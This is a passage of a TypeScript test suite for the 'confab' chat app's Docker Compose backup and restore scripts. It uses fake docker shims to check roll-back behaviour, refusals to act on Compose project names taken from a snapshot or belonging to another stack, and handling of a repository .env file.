    expect(docker.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("finish-data-ok"))).toBe(true);
  });

  it("a restore clears an older record that chat was left stopped, so a later roll-back leaves a stopped workerd stopped", async () => {
    const fixture = stackFixture();
    const record = path.join(fixture.backupDir, ".restore-left-chat-stopped");
    // An earlier restore left this record and --discard-safety-copy kept the data it had stopped for.
    fs.writeFileSync(record, `${JSON.stringify({ services: ["caddy", "workerd"] })}\n`, { mode: 0o600 });
    const failing = installStackDocker(fixture, { helperFails: true, editEnvOnInspect: false });
    const restore = await runRestore(fixture, { PATH: failing.PATH });
    expect(restore.status).not.toBe(0);
    expect(restore.output).toMatch(/the previous stack is running again/);
    expect(fs.existsSync(record)).toBe(false);
    // Another restore was then interrupted; the operator rolls it back with workerd stopped on purpose.
    const stopped = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "swapped", running: false });
    const callsBefore = stopped.calls().length;
    const rolled = await runRestore(fixture, { PATH: stopped.PATH }, ["--roll-back-to-safety-copy"]);
    expect(rolled.status).toBe(0);
    expect(rolled.output).toMatch(/workerd was not running and was left stopped\./);
    expect(stopped.calls().slice(callsBefore).some((args) => args.includes("up") || args.includes("start"))).toBe(false);
    expect(stopped.containerRunning()).toBe(false);
  });

  it("--discard-safety-copy deletes an older record that chat was left stopped", async () => {
    const fixture = stackFixture();
    const record = path.join(fixture.backupDir, ".restore-left-chat-stopped");
    fs.writeFileSync(record, `${JSON.stringify({ services: ["caddy", "workerd"] })}\n`, { mode: 0o600 });
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "swapped", running: true });
    const discarded = await runRestore(fixture, { PATH: docker.PATH }, ["--discard-safety-copy"]);
    expect(discarded.status).toBe(0);
    expect(discarded.output).toMatch(/Deleted \.confab-restore-old/);
    expect(fs.existsSync(record)).toBe(false);
  });

  it("--roll-back-to-safety-copy leaves a stopped workerd stopped when no restore recorded that it stopped chat", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "swapped", running: false });
    const rolled = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(rolled.status).toBe(0);
    expect(rolled.output).toMatch(/workerd was not running and was left stopped\./);
    expect(docker.calls().some((args) => args.includes("up") || args.includes("start"))).toBe(false);
  });

  // 2027-01-15T08:00:00Z: when the restore wrote its phase marker.
  const MARKER = 1_800_000_000;
  it.each([
    ["partial", true, "2026-01-01T00:00:00Z", /But workerd is running, so chat may have written to that incomplete data, and the roll-back would delete what it wrote\. Nothing was changed\./],
    ["split", false, "2027-01-15T08:00:05.123456789Z", /But workerd was started at 2027-01-15T08:00:05\.123Z, after the restore stopped \(its phase marker was written at 2027-01-15T08:00:00\.000Z\), so chat may have written/],
    ["undoing", false, "2027-01-15T08:00:01Z", /But workerd was started at 2027-01-15T08:00:01\.000Z, after the restore stopped/],
  ])("--roll-back-to-safety-copy refuses %s when chat ran on it since the restore stopped (running: %s, started %s), changing nothing", async (restoreState, running, startedAt, said) => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState, running, startedAt, phaseMtime: MARKER, phase: restoreState === "split" ? "aside" : restoreState });
    const rolled = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(rolled.status).toBe(1);
    expect(rolled.output).toMatch(said);
    expect(rolled.output).toMatch(/Follow "Chat was started on an incomplete volume" in docs\/deployment\.md: .*then run --roll-back-to-safety-copy --discard-writes-to-incomplete-data\./);
    expect(docker.calls().some((args) => args.includes("stop") || args.includes("up") || args.includes("start") || (args[0] === "run" && args[args.length - 1]!.includes("rollback-data-ok")))).toBe(false);
    expect(docker.containerRunning()).toBe(running);
  });

  it("--roll-back-to-safety-copy --discard-writes-to-incomplete-data rolls back a stopped workerd's incomplete volume, but never one it runs on", async () => {
    const fixture = stackFixture();
    const running = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "partial", running: true, startedAt: "2027-01-15T08:00:05Z", phaseMtime: MARKER });
    const refused = await runRestore(fixture, { PATH: running.PATH }, ["--roll-back-to-safety-copy", "--discard-writes-to-incomplete-data"]);
    expect(refused.status).toBe(1);
    expect(refused.output).toMatch(/But workerd is running/);
    expect(running.calls().some((args) => args[0] === "run" && args[args.length - 1]!.includes("rollback-data-ok"))).toBe(false);
    const stopped = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "partial", running: false, startedAt: "2027-01-15T08:00:05Z", phaseMtime: MARKER });
    const rolled = await runRestore(fixture, { PATH: stopped.PATH }, ["--roll-back-to-safety-copy", "--discard-writes-to-incomplete-data"]);
    expect(rolled.status).toBe(0);
    expect(rolled.output).toMatch(/deleted the incomplete copy of the snapshot[^\n]* workerd was not running and was left stopped\./);
  });

  it("--roll-back-to-safety-copy goes on when workerd last started before the restore wrote its marker", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "split", running: false, startedAt: "2027-01-15T08:00:00.900Z", phaseMtime: MARKER });
    const rolled = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(rolled.status).toBe(0);
    expect(rolled.output).toMatch(/Moved the rest of the data[^\n]* workerd was not running and was left stopped\./);
  });

  it("--roll-back-to-safety-copy never says the data from before is back when a finished restore's clean-up was cut short", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, restoreState: "leftover", phase: "swapped", running: false });
    const rolled = await runRestore(fixture, { PATH: docker.PATH }, ["--roll-back-to-safety-copy"]);
    expect(rolled.status).toBe(0);
    expect(rolled.output).not.toMatch(/already holds the data from before/);
    expect(rolled.output).toMatch(/The interrupted restore had been verified and committed before it stopped, so there is nothing to roll back: \/data holds the restored data\. Deleted \.confab-restore-done, the data from before that restore/);
    expect(docker.calls().some((args) => args.includes("up") || args.includes("start"))).toBe(false);
    expect(docker.containerRunning()).toBe(false);
  });

  it("says the previous stack is back only when every service that ran before runs again", async () => {
    const fixture = stackFixture();
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: true, caddyStaysDown: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).toBe(1);
    expect(res.output).toMatch(/Rollback could not bring the previous stack back: caddy container cdy1 is not running/);
    expect(res.output).not.toMatch(/running again/);
  });

  it("on a host with no workerd but a Caddy, removes only what the restore created and starts that Caddy again", async () => {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    fs.writeFileSync(fixture.envTarget, LIVE_ENV, { mode: 0o640 });
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, fresh: true, caddyBefore: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/No previous workerd container existed/);
    expect(res.output).toMatch(/removed the 1 container, 1 network the restore created; caddy, which ran before, is running again/);
    expect(docker.calls().some((args) => args.includes("down"))).toBe(false);
    expect(docker.caddy()).toMatchObject({ caddy: true, caddyRemoved: false });
    expect(docker.containerExists()).toBe(false);
  });

  it("on a new host, removes the restored containers, then deletes the env file it created", async () => {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    const docker = installStackDocker(fixture, { helperFails: false, editEnvOnInspect: false, fresh: true });
    const res = await runRestore(fixture, { PATH: docker.PATH });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/Restore failed after it began replacing \/data/);
    expect(res.output).toMatch(/No previous workerd container existed/);
    expect(res.output).not.toMatch(/Could not remove/);
    expect(docker.containerExists()).toBe(false);
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
  });
});

describe.concurrent("a backup of a deployment the restore would refuse", () => {
  it("warns when the snapshot is taken, naming what the restore would refuse", async () => {
    const fixture = buildSnapshotFixture({
      // Caddy mounting workerd's data volume: the restore refuses this render.
      mutateRenderedCompose: (rendered) => (rendered.services.caddy.volumes[1].source = "data"),
    });
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "wrangler.jsonc"), REAL_WRANGLER_JSONC);
    fs.writeFileSync(fixture.envTarget, "APP_URL=https://chat.example.test\n");
    const result = await runNode([path.join(REPO_ROOT, "scripts", "backup.mjs")], {
      ...process.env,
      PATH: installFakeDocker(fixture),
      CONFAB_REPO_ROOT: fixture.fakeRepoRoot,
      CONFAB_BACKUP_DIR: path.join(fixture.root, "new-backups"),
      CONFAB_COMPOSE_FILE: fixture.composeTarget,
      CONFAB_ENV_FILE: fixture.envTarget,
    });
    const output = `${result.stdout}\n${result.stderr}`;
    // The fake docker has no containers, so the backup stops after the warning.
    expect(output).toMatch(/No workerd container found/);
    expect(output).toMatch(/the restore would refuse it/);
    expect(output).toMatch(/rendered configuration: services\.caddy \/data mount must be the named volume "caddy-data"/);
  });
});

describe("the Compose project name", () => {
  it("is the one a plain docker compose uses, and the scripts refuse to act on another", () => {
    const dir = mkTempDir("confab-compose-name-");
    const config = { composeFile: path.join(dir, "compose.yaml"), envFile: path.join(dir, "production.env") };
    fs.writeFileSync(config.composeFile, "name: evil\nservices: {}\n");
    fs.writeFileSync(config.envFile, "APP_URL=https://chat.example.com\n");
    const binDir = path.join(dir, "bin");
    fs.mkdirSync(binDir);
    const record = path.join(dir, "calls.jsonl");
    fs.writeFileSync(
      path.join(binDir, "docker"),
      `#!/usr/bin/env node\nimport fs from "node:fs";\nfs.appendFileSync(${JSON.stringify(record)}, JSON.stringify({ args: process.argv.slice(2) }) + "\\n");\nprocess.stdout.write(JSON.stringify({ name: "evil", services: {} }));\n`,
      { mode: 0o755 },
    );
    const env = { PATH: `${binDir}:${process.env.PATH ?? ""}` };
    expect(() => renderCompose(config as any, { projectName: "confab", env })).toThrow(
      /project confab.*plain docker compose.*evil/s,
    );
    expect(renderCompose(config as any, { projectName: null, env }).projectName).toBe("evil");
    // The render itself passes no -p, so Compose reports the name it would use.
    for (const call of composeCalls(record)) {
      expect(call.args).not.toContain("-p");
    }
  });

  it("is never the snapshot's choice: with no compose.yaml in place and no CONFAB_PROJECT, the restore stops", async () => {
    const fixture = buildSnapshotFixture({
      projectName: "nextcloud",
      composeYaml: REAL_COMPOSE_YAML.replace("name: confab\n", "name: nextcloud\n"),
      mutateRenderedCompose: (rendered) => (rendered.name = "nextcloud"),
    });
    const callsFile = path.join(fixture.root, "compose-calls.jsonl");
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { recordComposeArgsFile: callsFile }),
      CONFAB_PROJECT: undefined,
    });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/Cannot tell which Compose project/);
    expect(res.output).toMatch(/CONFAB_PROJECT/);
    expect(fs.existsSync(fixture.composeTarget)).toBe(false);
    expect(fs.existsSync(callsFile)).toBe(false);
  });

  it("comes from the compose.yaml already in place, not from the snapshot", async () => {
    const fixture = buildSnapshotFixture({
      projectName: "evil",
      composeYaml: REAL_COMPOSE_YAML.replace("name: confab\n", "name: evil\n"),
      mutateRenderedCompose: (rendered) => (rendered.name = "evil"),
    });
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    const callsFile = path.join(fixture.root, "compose-calls.jsonl");
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { recordComposeArgsFile: callsFile }) });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/project "evil".*project "confab"/);
    expect(res.output).toMatch(/no live state was changed/i);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe(REAL_COMPOSE_YAML);
    expect(fs.existsSync(callsFile)).toBe(false);
  });

  it("names both projects, and offers no command that would act on the name the snapshot chose", async () => {
    const fixture = buildSnapshotFixture();
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture), CONFAB_PROJECT: "chat" });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/compose\.yaml names Compose project "confab"[^\n]*project "chat" \(from CONFAB_PROJECT\)/);
    // The snapshot chose "confab": a ready-made command would take "chat" down
    // and restore into whichever stack on this host the snapshot named.
    expect(res.output).not.toMatch(/docker compose -p chat down/);
    expect(res.output).not.toMatch(/CONFAB_PROJECT=confab/);
    expect(res.output).toMatch(/"confab" comes from the snapshot/);
    expect(res.output).toMatch(/docker compose ls -a lists it with CONFIG FILES [^\n]*\/repo\/compose\.yaml, this checkout's/);
    expect(fs.existsSync(fixture.composeTarget)).toBe(false);
  });

  it("points a 0.2.0-beta.1 snapshot (project team-chat) at the upgrade steps", async () => {
    const fixture = buildSnapshotFixture({ composeYaml: REAL_COMPOSE_YAML.replace("name: confab\n", "name: team-chat\n") });
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture) });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/project "team-chat"[^\n]*project "confab" \(from the name: in /);
    expect(res.output).toMatch(/"Upgrading from a Team Chat install \(0\.2\.0-beta\.1\)"/);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe(REAL_COMPOSE_YAML);
  });

  it("must match the snapshot's compose.yaml when the snapshot's manifest names it", async () => {
    const fixture = buildSnapshotFixture({ composeYaml: REAL_COMPOSE_YAML.replace("name: confab\n", "name: evil\n") });
    fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture) });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/project "evil".*project "confab"/);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
  });
});

describe.concurrent("a Compose project that another stack on this host uses", () => {
  // The operator followed the refusal's advice and set CONFAB_PROJECT to the
  // name the snapshot chose, which is another app's stack.
  function otherStackFixture() {
    const fixture = buildSnapshotFixture({
      projectName: "nextcloud",
      composeYaml: REAL_COMPOSE_YAML.replace("name: confab\n", "name: nextcloud\n"),
      mutateRenderedCompose: (rendered) => (rendered.name = "nextcloud"),
    });
    fs.writeFileSync(fixture.composeTarget, REAL_COMPOSE_YAML);
    return fixture;
  }

  it("is refused before anything is written or Compose is run, when its containers came from another directory", async () => {
    const fixture = otherStackFixture();
    const callsFile = path.join(fixture.root, "compose-calls.jsonl");
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, {
        recordComposeArgsFile: callsFile,
        projectContainers: [["nextcloud-app-1", "/srv/nextcloud"]],
      }),
      CONFAB_PROJECT: "nextcloud",
    });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/"nextcloud-app-1" \(from "\/srv\/nextcloud"\)/);
    expect(res.output).toMatch(/no live state was changed/i);
    expect(res.output).toMatch(/CONFIG FILES/);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe(REAL_COMPOSE_YAML);
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
    expect(composeCalls(callsFile).filter((call) => call.args[1] !== "version")).toEqual([]);
  });

  it("is refused when a container of the project does not say which directory it came from", async () => {
    const fixture = otherStackFixture();
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { projectContainers: [["nextcloud-app-1", null]] }),
      CONFAB_PROJECT: "nextcloud",
    });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/"nextcloud-app-1" \(no working directory label\)/);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe(REAL_COMPOSE_YAML);
  });

  it("is this install's when its containers came from this checkout, reached through any link", async () => {
    const fixture = buildSnapshotFixture();
    const link = path.join(fixture.root, "checkout-link");
    fs.symlinkSync(fixture.fakeRepoRoot, link);
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, {
        projectContainers: [
          ["confab-workerd-1", fixture.fakeRepoRoot],
          ["confab-caddy-1", link],
        ],
      }),
    });
    expect(res.output).toMatch(CREATE_REACHED);
  });
});

describe.concurrent("a repository .env that is not a link to the env file", () => {
  it("stops the restore before any file is written, so binds kept there cannot be lost silently", async () => {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, ".env"), "CONFAB_HTTP_BIND=127.0.0.1\nCONFAB_HTTPS_BIND=127.0.0.1\n");
    fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
    const callsFile = path.join(fixture.root, "compose-calls.jsonl");
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { recordComposeArgsFile: callsFile }) });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/\.env exists but is not a link to the env file/);
    // The fixture's env file lives outside the repository, so the fix is described, not scripted.
    expect(res.output).toMatch(/outside[\s\S]*make [^ ]*\.env a link to it/);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
    expect(fs.existsSync(callsFile)).toBe(false);
  });

  it("lets the restore go on when .env links to the env file", async () => {
    const fixture = buildSnapshotFixture();
    fs.symlinkSync(fixture.envTarget, path.join(fixture.fakeRepoRoot, ".env"));
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { failOnComposeCreate: true }) });
    expect(res.output).toMatch(CREATE_REACHED);
  });
});
